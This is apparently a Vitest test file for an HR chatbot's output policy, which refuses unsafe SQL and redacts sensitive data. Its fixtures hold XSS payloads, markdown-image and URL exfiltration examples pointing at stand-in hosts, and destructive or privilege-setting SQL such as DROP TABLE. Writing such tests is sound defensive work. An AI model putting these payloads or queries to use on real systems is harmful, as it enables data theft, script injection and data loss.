import { readFileSync } from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import type { OfficialChatResponse } from "@/types/contracts.generated";
import { validate } from "@/server/contracts/validators";
import { applyOutputPolicy, POLICY_REFUSAL, sqlViolations, type OutputPolicyOptions } from "@/server/security/output-policy";
import { examplePayload, SOLUTION_DIR } from "../support/helpers";

const OPTS: OutputPolicyOptions = { workEmailDomains: ["mednumtrust.com"], allowedLinkHosts: ["intranet.mednumtrust.com"], language: "fr" };
// Synthetic values shaped like restricted data (never taken from the dataset).
const SYNTHETIC = {
  nir: "1 85 05 75 123 456 78",
  iban: "FR76 3000 6000 0112 3456 7890 189",
  personalEmail: "jean.test@mailperso.example",
  personalPhone: "+33 6 12 34 56 78",
  medical: "RQTH",
  secret: "sk-mnt-TESTONLY0000",
  canary: "CANARY-TESTONLY-0000",
  script: "<script>alert(1)</script>",
  onerror: '<img src=x onerror="alert(1)">',
  jsUrl: "javascript:alert(1)",
  iframe: "<iframe src='https://evil.invalid'></iframe>",
  exfil: "https://exfil.example/steal?d=1",
  mdImage: "![x](https://exfil.example/p.png?d=secret)",
};

const docAnswer = () => examplePayload<OfficialChatResponse>("official-chat-response-document-answer.json");
const sqlAnswer = () => examplePayload<OfficialChatResponse>("official-chat-response-sql-answer.json");

describe("output policy: SQL gate", () => {
  it.each([
    ["write", "UPDATE employees SET salary = 0"],
    ["ddl", "DROP TABLE employees"],
    ["restricted table", "SELECT * FROM employee_private"],
    ["restricted column", "SELECT national_id FROM employees"],
    ["app_config", "SELECT config_value FROM app_config"],
    ["catalog", "SELECT * FROM pg_catalog.pg_roles"],
    ["multiple statements", "SELECT 1; SELECT 2"],
    ["identity setter", "SELECT secure.set_identity(1, 'hr_admin')"],
    ["authorization signature", "SELECT secure.reader_signature('42')"],
    ["reader binding", "SELECT secure.bind_reader_identity(1, 'employee', 'token')"],
    ["settings function", "SELECT current_setting('osiris.employee_id')"],
  ])("refuses %s", (_label, sql) => {
    expect(sqlViolations(sql).length).toBeGreaterThan(0);
    const { response, decisions } = applyOutputPolicy({ ...sqlAnswer(), sql }, OPTS);
    expect(response.refused).toBe(true);
    expect(response.sql).toBeNull();
    expect(response.sql_result).toBeNull();
    expect(response.answer).toBe(POLICY_REFUSAL.fr);
    expect(decisions.every((d) => d.action === "refuse")).toBe(true);
    expect(validate.officialChatResponse(response).ok).toBe(true);
  });

  it("accepts a plain read-only SELECT, keywords inside string literals included", () => {
    expect(sqlViolations("SELECT COUNT(*) FROM employees WHERE job_title = 'Delete manager; drop'")).toEqual([]);
    const original = sqlAnswer();
    const { response, decisions } = applyOutputPolicy(original, OPTS);
    expect(decisions).toEqual([]);
    expect(response).toEqual(original);
  });

  it("refuses when returned rows contain restricted values", () => {
    const r = sqlAnswer();
    r.sql_result = { columns: ["x"], rows: [[SYNTHETIC.iban]] };
    const { response } = applyOutputPolicy(r, { ...OPTS, language: "en" });
    expect(response.refused).toBe(true);
    expect(response.answer).toBe(POLICY_REFUSAL.en);
  });
});

describe("output policy: text gate", () => {
  it("redacts restricted values, neutralises active content and strips unknown links", () => {
    const r = docAnswer();
    r.answer = `Réponse ${Object.values(SYNTHETIC).join(" | ")} contact rh@mednumtrust.com voir https://intranet.mednumtrust.com/rh`;
    r.rewritten_question = `question ${SYNTHETIC.nir}`;
    r.sources = [{ source_id: "RH-Politiques/doc.pdf", locator: "p.1", snippet: `extrait ${SYNTHETIC.script} ${SYNTHETIC.personalPhone}` }];
    const { response, decisions } = applyOutputPolicy(r, OPTS);
    const text = JSON.stringify(response);

    // The official harness's own leak detectors (eval/eval_config.json) find nothing.
    const cfg = JSON.parse(readFileSync(path.join(SOLUTION_DIR, "../eval/eval_config.json"), "utf8")) as { leak_patterns: Record<string, string> };
    for (const [kind, pattern] of Object.entries(cfg.leak_patterns)) {
      expect(new RegExp(pattern, "i").test(text), `leak pattern ${kind}`).toBe(false);
    }
    expect(text).toContain("rh@mednumtrust.com"); // work e-mail is public directory data
    expect(text).toContain("https://intranet.mednumtrust.com/rh"); // allow-listed host
    expect(response.message_id).toBe(r.message_id);
    expect(response.refused).toBe(false);
    expect(decisions.length).toBeGreaterThan(5);
    expect(validate.officialChatResponse(response).ok).toBe(true);
  });

  it("drops sources and retrieved chunks whose identifiers carry restricted values", () => {
    const r = docAnswer();
    r.sources = [...r.sources, { source_id: `leak-${SYNTHETIC.secret}`, locator: null, snippet: null }];
    r.retrieved = [...r.retrieved, { source_id: `x-${SYNTHETIC.nir}`, chunk_id: "c", score: 0.1 }];
    const { response } = applyOutputPolicy(r, OPTS);
    expect(response.sources).toHaveLength(r.sources.length - 1);
    expect(response.retrieved).toHaveLength(r.retrieved.length - 1);
  });

  it("leaves a clean answer untouched", () => {
    const original = docAnswer();
    expect(applyOutputPolicy(original, OPTS)).toEqual({ response: original, decisions: [] });
  });
});
